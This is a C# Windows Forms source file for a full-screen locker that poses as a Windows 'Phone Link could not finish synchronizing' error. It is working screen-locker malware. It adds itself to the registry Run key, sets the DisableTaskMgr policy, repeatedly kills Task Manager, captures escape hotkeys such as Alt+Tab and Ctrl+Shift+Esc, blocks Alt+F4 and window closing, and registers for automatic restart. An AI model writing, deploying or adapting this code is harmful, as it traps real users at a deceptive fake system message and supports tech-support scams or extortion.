using System;
using System.Diagnostics;
using System.Drawing;
using System.Runtime.InteropServices;
using System.Windows.Forms;
using Microsoft.Win32;

namespace PhoneLinkSyncNotice
{
    internal static class NativeMethods
    {
        public const int WM_HOTKEY = 0x0312;

        [DllImport("user32.dll", SetLastError = true)]
        public static extern bool RegisterHotKey(IntPtr hWnd, int id, uint fsModifiers, uint vk);

        [DllImport("user32.dll", SetLastError = true)]
        public static extern bool UnregisterHotKey(IntPtr hWnd, int id);

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        public static extern uint RegisterApplicationRestart(string pwzCommandline, int dwFlags);
    }

    public class LockForm : Form
    {
        private readonly Timer _taskmgrKillTimer;

        public LockForm(Rectangle bounds)
        {
            FormBorderStyle = FormBorderStyle.None;
            StartPosition = FormStartPosition.Manual;
            Bounds = bounds;
            TopMost = true;
            ShowInTaskbar = false;

            var pictureBox = new PictureBox();
            pictureBox.Image = SystemIcons.Error.ToBitmap();

            Label control = new Label
            {
                AutoSize = true,
                MaximumSize = new Size(400, 0),
                Font = new Font("Segoe UI", 9f, FontStyle.Bold),
                Text = "Phone Link could not finish synchronizing",
                Margin = new Padding(0, 0, 0, 8)
            };

            Label control2 = new Label
            {
                AutoSize = true,
                MaximumSize = new Size(400, 0),
                Text = "Windows has detected that your mobile device is not fully linked. To help protect system stability, this session cannot continue until Phone Link setup is completed.\r\n\r\nOpen Phone Link and finish linking your phone. This message will close automatically when setup is complete.",
                Margin = new Padding(0, 0, 0, 0)
            };

            Controls.Add(pictureBox);
            Controls.Add(control);
            Controls.Add(control2);

            _taskmgrKillTimer = new Timer { Interval = 800 };
            _taskmgrKillTimer.Tick += (_, _) => KillTaskManager();
        }

        protected override void OnLoad(EventArgs e)
        {
            base.OnLoad(e);
            InstallPersistence();
            DisableTaskManagerPolicy();
            RegisterBlockingHotkeys();
            NativeMethods.RegisterApplicationRestart("--restarted", 0);
            _taskmgrKillTimer.Start();
        }

        private void InstallPersistence()
        {
            string executablePath = Application.ExecutablePath;
            string value = ((executablePath.IndexOf(' ') >= 0) ? ("\"" + executablePath + "\"") : executablePath);
            using RegistryKey registryKey = Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Run", writable: true);
            registryKey?.SetValue("PhoneLinkSyncNotice", value, RegistryValueKind.String);
        }

        private void DisableTaskManagerPolicy()
        {
            using RegistryKey registryKey = Registry.CurrentUser.CreateSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System");
            registryKey?.SetValue("DisableTaskMgr", 1, RegistryValueKind.DWord);
        }

        private void KillTaskManager()
        {
            Process[] processesByName = Process.GetProcessesByName("Taskmgr");
            foreach (Process process in processesByName)
            {
                try
                {
                    process.Kill();
                }
                catch
                {
                }
            }
        }

        private void RegisterBlockingHotkeys()
        {
            NativeMethods.RegisterHotKey(base.Handle, 100, 16390u, 27u);
            NativeMethods.RegisterHotKey(base.Handle, 101, 16386u, 27u);
            NativeMethods.RegisterHotKey(base.Handle, 102, 16385u, 9u);
            NativeMethods.RegisterHotKey(base.Handle, 103, 16385u, 27u);
            NativeMethods.RegisterHotKey(base.Handle, 104, 16392u, 82u);
            NativeMethods.RegisterHotKey(base.Handle, 105, 16392u, 9u);
        }

        protected override bool ProcessCmdKey(ref Message msg, Keys keyData)
        {
            if (keyData == (Keys.F4 | Keys.Alt))
            {
                return true;
            }
            return base.ProcessCmdKey(ref msg, keyData);
        }

        protected override void OnFormClosing(FormClosingEventArgs e)
        {
            if (e.CloseReason == CloseReason.UserClosing)
            {
                e.Cancel = true;
            }
            base.OnFormClosing(e);
        }

        protected override void WndProc(ref Message m)
        {
            if (m.Msg == NativeMethods.WM_HOTKEY)
            {
                return;
            }
            base.WndProc(ref m);
        }
    }
}
